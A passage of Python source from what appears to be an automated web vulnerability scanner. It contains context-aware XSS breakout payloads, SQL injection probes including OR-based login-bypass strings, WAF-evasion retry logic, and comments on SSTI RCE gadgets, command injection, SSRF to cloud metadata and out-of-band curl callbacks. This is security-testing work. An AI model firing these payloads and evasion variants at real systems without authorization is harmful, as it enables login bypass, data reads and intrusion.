_XSS_ATTRNAME_RE = re.compile(r'([a-zA-Z_:][\w:.-]*)\s*=\s*["\']?[^"\'<>=]*$')
# DOM sinks whose presence next to a reflected canary inside <script> hints at DOM-based XSS.
_XSS_DOM_SINK_RE = re.compile(
    r"document\.write(?:ln)?\s*\(|\.innerHTML\b|\.outerHTML\b|insertAdjacentHTML|"
    r"\beval\s*\(|\bsetTimeout\s*\(|\bsetInterval\s*\(|\bFunction\s*\(|"
    r"location\s*=|location\.(?:href|hash|search|assign|replace)|\.src\s*=|"
    r"document\.cookie|createContextualFragment", re.I)
# Confirms a javascript: URI reflected raw inside a URI-bearing attribute (scheme not encoded).
_XSS_JS_URI_RE = re.compile(
    r'(?i)(?:href|src|xlink:href|action|formaction|data|poster|cite|srcdoc)'
    r'\s*=\s*["\']?\s*javascript:alert\(1\)')
# Multi-context polyglot: terminates the common raw-text/RCDATA/attr contexts then opens <svg>.
_XSS_POLYGLOT = ("'\"></title></textarea></style></script></noscript></template>"
                 "<svg/onload=alert(1)><!--")


def _xss_js_enclosing_quote(seg: str) -> str:
    """Scan a <script>-block substring up to the reflection point and return the currently-OPEN
    JS string delimiter (' " or `), or '' if the reflection sits in bare JS code. Respects
    backslash escapes and // and /* */ comments so a quote inside a comment isn't mistaken for an
    open string."""
    q = ""
    k = 0
    n = len(seg)
    while k < n:
        c = seg[k]
        if q:
            if c == "\\":
                k += 2
                continue
            if c == q:
                q = ""
        else:
            if c in ("'", '"', "`"):
                q = c
            elif c == "/" and k + 1 < n and seg[k + 1] == "/":
                nl = seg.find("\n", k)
                if nl < 0:
                    break
                k = nl
                continue
            elif c == "/" and k + 1 < n and seg[k + 1] == "*":
                en = seg.find("*/", k)
                if en < 0:
                    break
                k = en + 1
        k += 1
    return q


def _xss_attr_quote(tag: str) -> str:
    """Given the open-tag substring up to the reflection point, return the OPEN attribute-value
    quote (' or "), or '' when the value is unquoted (or we are in attribute-name position — an
    unquoted `>` breakout still closes the tag there)."""
    q = ""
    for c in tag:
        if q:
            if c == q:
                q = ""
        elif c in ('"', "'"):
            q = c
    return q


def _xss_classify(body: str, i: int) -> dict:
    """Classify the syntactic context of a reflection at index `i`. Returns a dict with keys:
      ctx   : 'script' | 'css' | 'comment' | 'attr' | 'text'
      quote : for 'script' the open JS-string delimiter; for 'attr' the open attr-value quote; else ''
      tag   : (attr only) enclosing tag name
      attr  : (attr only) current attribute name
      uri   : (attr only) True when the attribute carries a URI (href/src/...)."""
    pre = body[:i]
    low = pre.lower()
    so = low.rfind("<script")
    sc = low.rfind("</script")
    if so > sc and so >= 0:
        return {"ctx": "script", "quote": _xss_js_enclosing_quote(body[so:i])}
    yo = low.rfind("<style")
    yc = low.rfind("</style")
    if yo > yc and yo >= 0:
        return {"ctx": "css", "quote": ""}
    co = low.rfind("<!--")
    cc = low.rfind("-->")
    if co > cc and co >= 0:
        return {"ctx": "comment", "quote": ""}
    lt = pre.rfind("<")
    gt = pre.rfind(">")
    if lt > gt and lt >= 0:
        tag = body[lt:i]
        mtn = _XSS_TAGNAME_RE.match(tag)
        if mtn and not mtn.group(1):          # a start tag (not </...>): attribute region
            tagname = mtn.group(2).lower()
            quote = _xss_attr_quote(tag)
            attrname = ""
            ma = _XSS_ATTRNAME_RE.search(tag)
            if ma:
                attrname = ma.group(1).lower()
            uri = attrname in _XSS_URI_ATTRS
            return {"ctx": "attr", "quote": quote, "tag": tagname, "attr": attrname, "uri": uri}
    return {"ctx": "text", "quote": ""}


def _xss_vectors(ctx: str, quote: str, cx: dict) -> list:
    """Context-specific breakout vectors: (technique, payload, head, mode).
      mode 'after'   : payload is APPENDED after the canary; `head` is the literal structural prefix
                       that must survive VERBATIM right after the canary to confirm the breakout.
      mode 'replace' : payload REPLACES the value (canary spliced via \\x00M\\x00); `head` is a
                       compiled regex that must match the response to confirm."""
    svg = "<svg onload=alert(1)>"
    img = "<img src=x onerror=alert(1)>"
    out = []
    if ctx == "text":
        out.append(("html-text/svg", svg, "<svg", "after"))
        out.append(("html-text/img", img, "<img", "after"))
    elif ctx == "comment":
        out.append(("comment-breakout-bang", "--!>" + svg, "--!><svg", "after"))
        out.append(("comment-breakout", "-->" + svg, "--><svg", "after"))
    elif ctx == "css":
        out.append(("style-breakout", "</style>" + svg, "</style><svg", "after"))
    elif ctx == "script":
        if quote == '"':
            out.append(("js-dq-string-breakout", '";alert(1)//', '";', "after"))
        elif quote == "'":
            out.append(("js-sq-string-breakout", "';alert(1)//", "';", "after"))
        elif quote == "`":
            out.append(("js-template-breakout", "${alert(1)}", "${", "after"))
        else:
            out.append(("js-statement-breakout", ";alert(1)//", ";alert", "after"))
        # Universal: the HTML parser closes <script> even inside a JS string/comment.
        out.append(("script-tag-breakout", "</script>" + svg, "</script><svg", "after"))
    elif ctx == "attr":
        if quote == '"':
            out.append(("attr-dq-tag-breakout", '"><svg onload=alert(1)>', '"><svg', "after"))
            out.append(("attr-dq-handler", '" onmouseover="alert(1)', '" onmouseover=', "after"))
        elif quote == "'":
            out.append(("attr-sq-tag-breakout", "'><svg onload=alert(1)>", "'><svg", "after"))
            out.append(("attr-sq-handler", "' onmouseover='alert(1)", "' onmouseover=", "after"))
        else:
            out.append(("attr-unq-tag-breakout", "><svg onload=alert(1)>", "><svg", "after"))
            out.append(("attr-unq-handler", " onmouseover=alert(1) x=", " onmouseover=", "after"))
        if cx.get("uri"):
            out.append(("uri-javascript-scheme", "javascript:alert(1)//\x00M\x00",
                        _XSS_JS_URI_RE, "replace"))
    return out


# ── LFI / path-traversal — maximally comprehensive payload matrices & oracles ──
# Place at module scope (added right after the existing _LFI_PROBES block, ~line 1005).


#            label            up-token    one-slash  pre_encoded

_LFI_RCE_A, _LFI_RCE_B = 7919, 6553


# ── SSTI (deep, multi-engine) ────────────────────────────────────────────────
# Detection oracle: the engine evaluates arithmetic whose PRODUCT the literal payload never contains
# (reflection cannot produce it), the product is ABSENT from the baseline page, and a 2nd DISTINCT
# expression (different random factors) reproduces the behaviour. RCE oracle: a command whose OUTPUT
# cannot arise from reflection — `id` -> uid=NN(...), or `echo $((A+B))` whose SUM the literal (which
# carries only the addends A and B) can never contain.


# Math-evaluation syntaxes, one per engine family. `AAA`/`BBB` are factor sentinels (chosen so they
# never collide with the template sigils `{{ }} ${ } #{ } %{ } @( ) [[ ]]`). Several engines share a
# sigil (`${...}` = Freemarker/Mako/JSP-EL/Thymeleaf) — the label is the best-effort family; the
# oracle (product present AND literal absent AND absent-from-baseline AND cross-verified) is the proof.

# Per-engine RCE gadgets. `CMDCMD` is the command sentinel; CMDs are single-quote-free so they drop
# cleanly into the double-quoted string positions below. Java engines (Freemarker/Velocity/Thymeleaf)
# use OUTPUT-CAPTURING gadgets (Execute / Scanner) so the `id` oracle actually sees uid=...; PHP/Python/
# Ruby gadgets run through a shell so BOTH `id` and `echo $((A+B))` fire.

# Blind SSTI (no reflected output) — engine-driven out-of-band HTTP callback via `curl CBURL`.


# ── OS command injection (comprehensive) — payload families + reflection-proof oracles ────────
# `id` execution signature: `uid=NN(name) gid=NN(` is produced ONLY by actually running `id`; the
# `;id` payload contains no such text, so a match (absent from the base page) proves execution.
# Every separator / wrapper that starts (or command-substitutes) a second command — unix + windows.

# Time-based blind pairs: (control≈0s, slow≈5s, label). The control cancels the endpoint's own
# latency so only the INJECTED sleep remains in the differential; ping -c/-n provides a ~5s delay
# on hosts that lack /bin/sleep (busybox) or on Windows (ping -n 6 ≈ 5s of inter-echo waits).


# ── SSRF payload corpus & confirmation oracles ───────────────────────────────
# Insert this block at module scope immediately BEFORE `class ActiveAuditor:` (right after the
# _NON_ID_NUMERIC frozenset). It must come AFTER _XXE_FILE_RE (which it reuses) and after _url/re are
# imported — both hold at that location.


# Per-provider cloud-metadata signatures. Each matches tokens that ONLY appear in a real metadata
# response — or the metadata service's own "missing required header" error, which equally proves the
# server-side fetch reached the link-local endpoint (GCP/Azure reject header-less requests with a
# distinctive error rather than data).

# (provider, path-after-host, signature, host). Hosts that are IPv4 literals get the full encoding
# matrix from _ssrf_ip_reps(); hostnames (metadata.google.internal) are used verbatim.

# Internal-service banner signatures — a match ABSENT from the baseline and surviving reflection-strip
# means the server opened an internal socket and handed us the back-end's response.

# host:port pairs probed over the fetcher — curated, bounded set across IPv4 loopback and IPv6 [::1].

# Protocol-smuggling probes: (label, payload, signature). file:// is confirmed by local-file contents
# (_XXE_FILE_RE, reused — defined above), dict:// & gopher:// by an internal-service banner.

class ActiveAuditor:
    """Send crafted payloads to each insertion point and CONFIRM vulnerabilities by evidence:
    a new DB error, a boolean/timing differential, file contents returned, an evaluated math
    expression, or an out-of-band callback. This is the deterministic heart Burp calls "active
    scan" — the AI no longer has to hand-craft any of it."""

    # which insertion-point kinds are worth heavy testing (headers/cookies get lighter coverage)
    HEAVY_KINDS = ("query", "body", "path")
    # Class-level fallbacks so a bare ActiveAuditor.__new__(...) instance (unit tests that set
    # only .client to exercise the pure detectors) works without running the full __init__.
    # Real scans always run __init__, which overrides every one of these — detection is unchanged.
    oob = None
    time_checks = True
    max_points = 60
    _n = 0
    _oast_pending: list = []

    def __init__(self, client: HttpClient, oob=None, time_checks: bool = True,
                 max_points: int = 60):
        self.client = client
        self.oob = oob                    # optional Collaborator-like adapter (Layer 3 wires it)
        self.time_checks = time_checks
        self.max_points = max_points
        self._n = 0
        self._oast_pending: list = []     # (token, WebFinding-template) for correlate()
        self._xxe_seen: set = set()       # XXE/host-header/cache are per-ENDPOINT — run once per URL
        self._hosthdr_seen: set = set()
        self._cache_seen: set = set()
        self._csrf_seen: set = set()      # CSRF is per-FORM — evaluate a POST form once
        self._massassign_seen: set = set()  # mass-assignment is per-JSON-request — evaluate once
        self.coverage: list = []

    def _canary(self) -> str:
        self._n += 1
        return f"zqxj{self._n}z"

    def _blocked(self, r) -> bool:
        """A response that looks WAF/block-page rejected (status or body signature)."""
        return (bool(getattr(r, "error", "")) or (not getattr(r, "status", 0))
                or (r.status in _BLOCK_STATUS) or bool(_WAF_SIG.search(r.text or "")))

    def _xss_response_usable(self, response) -> bool:
        """Only successful executable-content responses can support reflected XSS."""
        if self._blocked(response) or not 200 <= response.status < 300:
            return False
        headers = getattr(response, "headers", {}) or {}
        content_type = next((str(value).lower() for key, value in headers.items()
                             if str(key).lower() == "content-type"), "")
        media_type = content_type.split(";", 1)[0].strip()
        return not media_type or media_type in {
            "text/html", "application/xhtml+xml", "application/xml", "text/xml", "image/svg+xml",
            "text/javascript", "application/javascript", "application/ecmascript", "text/ecmascript",
        }

    def _raw_query_req(self, ip: "InsertionPoint", raw_value: str) -> "Request":
        """A GET Request with ip.name = raw_value spliced RAW into the query (no re-encoding), so a
        PRE-ENCODED WAF-evasion payload (%2527, &#x27;) reaches the server intact — InsertionPoint.mutate
        would otherwise urlencode it again and defeat the evasion."""
        p = _url.urlparse(ip.base.url)
        parts, replaced = [], False
        for k, v in _url.parse_qsl(p.query, keep_blank_values=True):
            if k == ip.name:
                parts.append(f"{k}={raw_value}")
                replaced = True
            else:
                parts.append(f"{k}={_url.quote(v, safe='')}")
        if not replaced:
            parts.append(f"{ip.name}={raw_value}")
        return Request(method=ip.base.method, url=p._replace(query="&".join(parts)).geturl(),
                       headers=dict(ip.base.headers), body=ip.base.body, content_type=ip.base.content_type)

    async def _send_evasive(self, ip: "InsertionPoint", suffix: str):
        """Send `original+suffix`; if the response looks WAF-BLOCKED, RETRY with encoded/obfuscated
        variants of the payload ordered by the client's live WAF feedback (`preferred_evasion`)
        and respecting `recommended_delay` backoff. Returns the first NON-blocked response, or
        the blocked response if every variant is blocked too."""
        delay_fn = getattr(self.client, "recommended_delay", None)
        if callable(delay_fn):
            try:
                _delay = float(delay_fn(ip.base.url) or 0.0)
                if _delay > 0:
                    await asyncio.sleep(min(_delay, 1.5))
            except Exception:
                pass
        r = await self.client.send(ip.mutate(suffix, mode="append"))
        if not self._blocked(r):
            return r
        try:
            from agenticscanner.scanners.payload_mutations import mutations_with_names
        except Exception:
            return r
        variants = list(mutations_with_names(ip.original + suffix))
        # Reorder variants using live origin-level WAF feedback (B1).
        pref_fn = getattr(self.client, "preferred_evasion", None)
        if callable(pref_fn):
            try:
                prefs = [p.lower() for p in (pref_fn(ip.base.url) or [])]
                if prefs and prefs != ["none"]:
                    _alias = {
                        "url_encode": "url",
                        "double_url_encode": "double_url",
                        "case_variation": "mixed_case",
                        "comment_inline": "inline_comment",
                        "unicode": "unicode",
                    }
                    canon_prefs = [_alias.get(p, p) for p in prefs]

                    def _rank(pair):
                        name = str(pair[0]).lower()
                        if name in canon_prefs:
                            return (0, canon_prefs.index(name))
                        return (1, 0)
                    variants.sort(key=_rank)
            except Exception:
                pass
        for _name, mvar in variants:
            req = self._raw_query_req(ip, mvar) if ip.kind == "query" else ip.mutate(mvar, mode="replace")
            r2 = await self.client.send(req)
            if not self._blocked(r2):
                logger.info(f"[web_audit] WAF-evasion: '{_name}' encoding bypassed the block on "
                            f"{ip.name!r} @ {ip.base.url}")
                return r2
        return r

    def _is_auth_point(self, ip: InsertionPoint) -> bool:
        """Only probe OR-based login bypass on a plausible AUTH form: a body field whose name looks
        like a credential, OR any sibling body field that is a password field. This keeps search /
        comment / newsletter / filter inputs from being mislabelled as an 'auth bypass'."""
        if _AUTH_FIELD.search(ip.name or ""):
            return True
        try:
            for pp in enumerate_insertion_points(ip.base, include_headers=False):
                if pp.kind == "body" and _PW_FIELD.search(pp.name or ""):
                    return True
        except Exception:
            pass
        return False

    # -- SQL injection: error → status → quote-diff → UNION → boolean → stacked/time → auth → OOB ----
    # -- SQL injection: error → status → quote-diff → UNION → boolean → stacked/time → auth → OOB ----
    async def _sqli(self, ip: InsertionPoint, base: Response) -> list[WebFinding]:
        """MAXIMALLY COMPREHENSIVE SQLi: every technique family gets a REAL probe and a
        reflection-proof oracle. Families, in confirmation-strength order (first confirmed wins; the
        audit() dedup collapses to one finding per param, so we TRY many paths to maximise detection):
          error-based (all DBMS + extractvalue/CONVERT/CAST extraction), status-differential,
          quote-differential, UNION-based (column-count discovery + DB-COMPUTED reflected value),
          boolean-based blind (numeric/quote/paren, AND, confirmed with a 2nd constant pair),
          time-based blind (MySQL/PG/MSSQL/Oracle, statistical + proportional re-confirm; the stacked
          templates double as stacked-query proof), OR-based auth-bypass (login points only),
          and OOB/DNS exfil (registered for later correlation when self.oob is wired)."""
        if self._blocked(base) or not 200 <= base.status < 300:
            return []
        base_has_err = bool(_SQL_ERRORS.search(base.text))
        base_sig = _volatile_stripped_len(base.text)
        # ---- error-based: syntax breakers + DBMS error-extraction payloads --------------------------
        # WAF-evasive: a blocked quote is retried with %27/%2527/&#x27;/… so a WAF that filters a bare
        # quote cannot hide the injection. A NEW DB error absent from the baseline is reflection-proof
        # (the literal payload never contains the error text). r_quote is reused by the diffs below.
        r_quote = await self._send_evasive(ip, "'")
        for suf, label in _SQL_ERR_PROBES:
            r = r_quote if suf == "'" else await self._send_evasive(ip, suf)
            if not self._blocked(r) and _SQL_ERRORS.search(r.text) and not base_has_err:
                m = _SQL_ERRORS.search(r.text)
                return [WebFinding("sqli", "high", ip.base.url, ip.name,
                        f"error-based ({label}): appending {suf!r} produced a DB error: "
                        f"'{m.group(0)[:90]}'.", "error-based", 0.9, verified=True)]
        # status-transition — a lone quote that flips a 2xx baseline to a 5xx server error, reverted
        # by a balanced '', is a broken SQL query surfacing as HTTP 500. MANY real stacks (IIS/ASP
        # custom errors, hardened apps) return a GENERIC 500 with NO SQL text and NO usable size-diff,
        # so both the error-string and size paths miss it — this status flip is the reliable general
        # signal. (This is exactly why showforum.asp?id / showthread.asp?id — 200 then 500 on a quote —
        # were reported only as IDOR: the size-diff never fired on the erroring page.)
        if (ip.kind in self.HEAVY_KINDS and base.status and 200 <= base.status < 400
                and r_quote.status and 500 <= r_quote.status < 600 and not base_has_err):
            # A lone quote broke a 2xx page into a 5xx. Confirm it's SQL (not an app that 5xx's on any
            # junk) with a restore that returns to baseline. Two contexts: '' balances a STRING param
            # (x='1''' ok); " AND 1=1" balances a NUMERIC param (id=1' breaks, id=1 AND 1=1 runs and
            # returns the SAME row → injectable). Numeric restore also checks the body ~ baseline so a
            # generic 200 error page can't pass. Covers showforum/showthread id that '' alone missed.
            for restore, need_sig in (("''", False), (" AND 1=1", True)):
                rb = await self.client.send(ip.mutate(ip.original + restore))
                if not (rb.status and 200 <= rb.status < 400):
                    continue
                if need_sig and not _close(_volatile_stripped_len(rb.text), base_sig, tol=0.2, floor=200):
                    continue
                return [WebFinding("sqli", "high", ip.base.url, ip.name,
                        f"quote breaks the query (HTTP {base.status}->{r_quote.status}); '{restore.strip()}' "
                        f"restores it (HTTP {rb.status}) — SQL injection confirmed (status-differential).",
                        "quote-diff", 0.9, verified=True)]
        # quote-differential — an odd quote breaks the query (response changes a lot) and a
        # balanced pair restores it. Reliable even when NO error string is shown (testaspnet:
        # id=2' returns a blank page, id=2'' returns the article again).
        if not self._blocked(r_quote) and ip.kind in self.HEAVY_KINDS and base_sig > 200:
            qsig = _volatile_stripped_len(r_quote.text)
            if r_quote.status and abs(qsig - base_sig) > max(200, 0.25 * base_sig):
                rb = await self.client.send(ip.mutate(ip.original + "''"))
                if (rb.status == base.status and not self._blocked(rb)
                        and _close(_volatile_stripped_len(rb.text), base_sig, tol=0.12, floor=200)):
                    return [WebFinding("sqli", "high", ip.base.url, ip.name,
                            f"quote-differential: appending a single quote changed the response "
                            f"(sig {base_sig}->{qsig}) and a balanced '' restored it (sig "
                            f"{_volatile_stripped_len(rb.text)}) — SQL injection confirmed.",
                            "quote-diff", 0.85, verified=True)]
        # ---- UNION-based: column-count discovery + DB-COMPUTED reflected value -----------------------
        # Oracle discipline: the data column carries an ARITHMETIC expression `a*b`; the DB computes the
        # PRODUCT, which the literal payload never contains. Seeing the product in the response (and NOT
        # in the baseline, and NOT merely our echoed expression) proves the UNION executed — reflection
        # alone can never trigger it. The product is placed in every column, so whichever column is
        # string-typed surfaces it; we sweep the column count to find the valid arity.
        if base.status and ip.kind in self.HEAVY_KINDS and not self._blocked(r_quote):
            a, b = _random.randint(10000, 99999), _random.randint(10000, 99999)
            prod, expr = str(a * b), f"{a}*{b}"
            if prod not in (base.text or ""):          # guard: product must be NEW, not a page constant
                for ctx_name, tmpl in _UNION_CTX:
                    for n in range(1, _MAX_UNION_COLS + 1):
                        cols = ",".join([expr] * n)
                        suffix = tmpl.format(cols=cols)
                        r = await self._send_evasive(ip, suffix)
                        if not r.status or self._blocked(r):
                            continue
                        # reflection-proof: the COMPUTED product appears, it was absent from base, and
                        # it is not just our literal `a*b` being echoed back verbatim.
                        if prod in (r.text or "") and prod not in (base.text or ""):
                            cnt_expr = (r.text or "").count(expr)
                            cnt_prod = (r.text or "").count(prod)
                            if cnt_prod > cnt_expr:
                                return [WebFinding("sqli", "critical", ip.base.url, ip.name,
                                        f"UNION-based ({ctx_name}, {n} columns): injected "
                                        f"`UNION SELECT {expr}` and the DB-computed product {prod} was "
                                        f"returned in a result column — full data-read SQL injection.",
                                        "union-based", 0.95, verified=True)]
        # boolean-based (numeric + string contexts)
        if base.status and ip.kind in self.HEAVY_KINDS:
            def _bool_hit(rt, rf, t_suf, f_suf, tech):
                if not (rt.status and rf.status):
                    return None
                # BOTH probes must be genuine (non-blocked) responses. A 429/403/WAF page on EITHER
                # side is rate-limiting/blocking NOISE, not SQL boolean logic — this is the true root
                # of the brokencrystals phantom SQLi: rapid probes hit 429 and a 200-vs-429 size delta
                # looked exactly like a boolean differential. Require the FALSE side (rf) to be a real
                # response with the SAME status as baseline, not just the TRUE side.
                if self._blocked(rt) or self._blocked(rf) or rf.status != base.status:
                    return None
                st, sf = _volatile_stripped_len(rt.text), _volatile_stripped_len(rf.text)
                if (rt.status == base.status and _close(st, base_sig)
                        and not _close(st, sf) and abs(st - sf) > max(48, 0.03 * max(st, sf, 1))):
                    return WebFinding("sqli", "high", ip.base.url, ip.name,
                            f"{tech}: TRUE({t_suf})~baseline(sig={st}~{base_sig}) but "
                            f"FALSE({f_suf}) differs (sig={sf}). Injectable.",
                            tech, 0.85, verified=True)
                return None
            # (true, false, CONFIRM-true, CONFIRM-false) — the confirm pair uses DIFFERENT constants.
            # A genuine boolean SQLi satisfies true~baseline / false!=baseline for BOTH pairs; a
            # content-driven false positive on a static-ish endpoint (the /manifest.json & /css phantom
            # SQLi — where appended text changes the response size but does NOT follow SQL boolean logic)
            # will NOT reproduce the pattern with 7=7 / 7=8, so it is discarded instead of reported.
            _pairs = ((" AND 1=1", " AND 1=2", " AND 7=7", " AND 7=8"),
                      ("' AND '1'='1", "' AND '1'='2", "' AND '7'='7", "' AND '7'='8"),
                      ("\" AND \"1\"=\"1", "\" AND \"1\"=\"2", "\" AND \"7\"=\"7", "\" AND \"7\"=\"8"))
            bool_blocked = False

            async def _try_bool(mut, tech):
                nonlocal bool_blocked
                for t_suf, f_suf, ct, cf in _pairs:
                    rt = await self.client.send(ip.mutate(ip.original + mut(t_suf)))
                    rf = await self.client.send(ip.mutate(ip.original + mut(f_suf)))
                    if self._blocked(rt) or self._blocked(rf):
                        bool_blocked = True
                    hit = _bool_hit(rt, rf, mut(t_suf), mut(f_suf), tech)
                    if not hit:
                        continue
                    # CONFIRM: the differently-numbered pair must show the SAME true~baseline/false!=base
                    # pattern, else the first diff was content-driven (not SQL) → false positive.
                    rct = await self.client.send(ip.mutate(ip.original + mut(ct)))
                    rcf = await self.client.send(ip.mutate(ip.original + mut(cf)))
                    if _bool_hit(rct, rcf, mut(ct), mut(cf), tech):
                        return hit
                    logger.debug(f"[web_audit] boolean SQLi on {ip.name} NOT confirmed by 7=7/7=8 pair "
                                 f"— discarding as content-driven false positive")
                return None

            _res = await _try_bool(lambda s: s, "boolean-based")
            if _res:
                return [_res]
            # WAF-evasion fallback (additive — only when a raw boolean probe was BLOCKED, so it never
            # changes the verdict above): retry with SQL-comment / case mutations that dodge naive
            # keyword+space WAF signatures while still reaching the DB parser. Same confirm requirement.
            if bool_blocked:
                for enc_name, mut in _EVASIONS:
                    _res = await _try_bool(mut, f"boolean-based/{enc_name}")
                    if _res:
                        return [_res]
        # login-bypass (OR-based): AND-boolean/quote-diff MISS auth forms because both a true and a
        # false test still FAIL the login and return the same page. An OR-injection that actually
        # AUTHENTICATES yields a redirect / new Set-Cookie / different page vs a deliberately-bad
        # login (this is what the CTF /login.php usr param needed). Hardened against false positives:
        #   * gated to plausible AUTH forms only (_is_auth_point) — not search/comment/filter fields;
        #   * a new session cookie or a login-shaped first-hop status change is a CONFIRMED bypass
        #     (redirect-chain aware, so 302->dashboard is not flattened by follow_redirects);
        #   * a flip INTO a WAF/validation status (_BLOCK_STATUS / 5xx) is NOT an auth signal;
        #   * a size-only difference is reported UNVERIFIED, and only after a stability control
        #     (two bad logins agree) plus a reproduction (the winning payload repeats) — a mere size
        #     delta can be a block/validation page, so the engine must prove it with a real login.
        if ip.kind == "body" and self._is_auth_point(ip):
            bad1 = await self.client.send(ip.mutate("zzq" + self._canary() + "no"))
            bad2 = await self.client.send(ip.mutate("zzq" + self._canary() + "no"))
            b1, b2 = _volatile_stripped_len(bad1.text), _volatile_stripped_len(bad2.text)
            # the plain failed login must itself be a normal (non-blocked) response for signals to
            # mean anything; if the endpoint blocks even that, bail.
            bad_ok = bool(bad1.status) and bad1.first_status < 400 and bool(bad2.status)
            stable = bad_ok and _close(b1, b2, tol=0.05, floor=40)   # steady page => size is signal
            for byp in ("' OR '1'='1'-- -", "' OR 1=1-- -", "' OR '1'='1"):
                if not bad_ok:
                    break
                yes = await self.client.send(ip.mutate(byp))
                if not yes.status:
                    continue
                ysig = _volatile_stripped_len(yes.text)
                new_cookie = yes.chain_set_cookie and not bad1.chain_set_cookie
                status_signal = (yes.first_status != bad1.first_status
                                 and yes.first_status not in _BLOCK_STATUS
                                 and yes.first_status < 500)
                if new_cookie or status_signal:
                    how = "new session cookie set" if new_cookie else \
                          f"first-hop status {bad1.first_status}->{yes.first_status}"
                    return [WebFinding("sqli", "critical", ip.base.url, ip.name,
                            f"auth-bypass SQLi: `{byp}` in '{ip.name}' authenticated ({how}, vs a bad "
                            f"login) — login bypass.", "login-bypass", 0.9, verified=True)]
                # weak signal: response-size difference only. Require a stable endpoint, a normal
                # (non-block, non-error) yes response, AND that the delta reproduces, then report
                # UNVERIFIED (size alone can be a WAF/validation page, not a real auth bypass).
                yes_ok = yes.first_status not in _BLOCK_STATUS and yes.first_status < 500
                if yes_ok and stable and not _close(ysig, b1) and abs(ysig - b1) > max(120, 0.2 * max(ysig, b1, 1)):
                    yes2 = await self.client.send(ip.mutate(byp))
                    y2 = _volatile_stripped_len(yes2.text)
                    if bool(yes2.status) and yes2.first_status not in _BLOCK_STATUS \
                            and yes2.first_status < 500 and abs(y2 - b1) > max(120, 0.2 * max(y2, b1, 1)):
                        return [WebFinding("sqli", "high", ip.base.url, ip.name,
                                f"possible auth-bypass SQLi: `{byp}` in '{ip.name}' changed the login "
                                f"response size (sig {b1}->{ysig}, reproduced {y2}) vs a bad login — "
                                f"needs a real login to confirm.", "login-bypass", 0.5, verified=False)]
        # ---- time-based blind (statistical + proportional re-confirm) --------------------------------
        # Multi-DBMS (MySQL/PG/MSSQL/Oracle) across string/numeric/paren/stacked contexts. For each
        # template: its own d=0 instance is the control (isolating the sleep from query-shape overhead),
        # a d=5 instance must add a clear delay, and a d=2 re-confirm must show the delay SCALE DOWN with
        # the requested seconds — network jitter does not scale with {d}, so this rejects it. The stacked
        # templates double as the stacked-query oracle.
        if self.time_checks and ip.kind in self.HEAVY_KINDS and base.elapsed_ms < 3000:
            D, D2 = 5, 2
            # Jitter PRE-GATE: sample the target's baseline latency spread first. Time-based blind is
            # unreliable on a high-jitter host (e.g. a slow shared dyno), where random multi-second
            # swings masquerade as an injected sleep — so if the control spread is large, skip
            # time-based entirely rather than emit a jitter-driven false positive (the whole Juice-Shop
            # /Heroku false-positive cluster came from a 2s probe that measured 3.6s of pure jitter).
            jit = []
            for _ in range(3):
                c0 = await self.client.send(ip.mutate(ip.original))
                if c0.status and not self._blocked(c0):
                    jit.append(c0.elapsed_ms)
            if len(jit) == 3 and (max(jit) - min(jit)) <= 1500:
                base_ms = sorted(jit)[1]   # median baseline latency
                for dbms, ctx, tmpl in _SQL_TIME_TMPL:
                    rnd, key = _random.randint(1000, 9999), self._canary()
                    def _p(d):
                        return tmpl.format(o=ip.original, d=d, r=rnd, k=key)
                    ctrl = await self.client.send(ip.mutate(_p(0)))
                    if not ctrl.status or self._blocked(ctrl):
                        continue
                    ctrl_ms = max(ctrl.elapsed_ms, base_ms)   # conservative baseline (never inflate the delta)
                    slow = await self.client.send(ip.mutate(_p(D)))
                    big = slow.elapsed_ms - ctrl_ms
                    # A REAL sleep lands in a TIGHT BAND around the requested seconds; jitter does not.
                    # The 5s delay must be ~5s (not 9s), so an over-long jittery response is rejected too.
                    if not (slow.status and D * 1000 * 0.8 <= big <= D * 1000 * 1.5):
                        continue
                    slow2 = await self.client.send(ip.mutate(_p(D2)))   # proportional re-confirm
                    small = slow2.elapsed_ms - ctrl_ms
                    # the 2s delay must be ~2s AND the (5s-2s) difference ~3s — both banded, so a jittery
                    # 2s probe that measured 3.6s is rejected (it is outside the 2s band).
                    if not (slow2.status and D2 * 1000 * 0.55 <= small <= D2 * 1000 * 1.8
                            and (D - D2) * 1000 * 0.6 <= (big - small) <= (D - D2) * 1000 * 1.7):
                        continue
                    # final re-confirm: a 2nd 5s probe must ALSO land in the ~5s band (beats a one-off spike)
                    slow3 = await self.client.send(ip.mutate(_p(D)))
                    big3 = slow3.elapsed_ms - ctrl_ms
                    if slow3.status and D * 1000 * 0.8 <= big3 <= D * 1000 * 1.6:
                        tech = "stacked-queries" if ctx == "stacked" else "time-based"
                        return [WebFinding("sqli", "high", ip.base.url, ip.name,
                                f"{tech} ({dbms}/{ctx}): {D}s/{D2}s sleeps added {big:.0f}/{small:.0f}ms over a "
                                f"median baseline ({base_ms:.0f}ms, jitter<=1.5s) — both within the expected "
                                f"band and proportional, re-confirmed. A genuine server-side delay, not jitter.",
                                tech, 0.9, verified=True)]
        # ---- OOB / DNS exfil (blind, correlated later) ----------------------------------------------
        # When a Collaborator-like adapter is wired, fire DBMS-specific out-of-band callbacks (the only
        # way to confirm fully-blind stacked SQLi with no in-band differential) and register the token;
        # correlate_oast() checks for the hit after the scan. Guarded per the contract.
        if (self.oob and hasattr(self.oob, "new_payload") and ip.kind in self.HEAVY_KINDS
                and not self._blocked(r_quote)):
            try:
                token, cb = self.oob.new_payload()
                host = cb.split("//", 1)[-1].strip("/").split("/")[0]
                for _name, tmpl in _SQL_OOB_TMPL:
                    await self.client.send(ip.mutate(ip.original + tmpl.format(o="", host=host)))
                self._oast_pending.append((token, WebFinding(
                    "sqli", "critical", ip.base.url, ip.name,
                    f"out-of-band SQLi: a DBMS network callback to the collaborator was expected on "
                    f"token {token} (blind/stacked SQL injection confirmed via OAST).",
                    "oast", 0.95, verified=True)))
            except Exception:
                pass
        return []

    async def _xss(self, ip: InsertionPoint, base: Response) -> list[WebFinding]:
        """Reflected / DOM / context-aware XSS. Two-phase, low-FP + low-FN:
        PHASE 1 reflects a CLEAN alnum canary (no structural chars) to locate every reflection and
        classify its EXACT syntactic context (html-text, single/double/unquoted attribute, URI/href
        attribute, inside <script> JS string '/"/`, bare JS statement, HTML comment, <style>/CSS).
        PHASE 2 emits a context-SPECIFIC breakout per distinct context and CONFIRMS by an exact
        raw-survival oracle: the structural breakout head (e.g. `"><svg`, `</script><svg`, `';`, `${`)
        must appear LITERALLY immediately after the canary in the response, i.e. UNENCODED and not
        backslash/entity-escaped. A multi-context polyglot is the fallback when context is ambiguous,
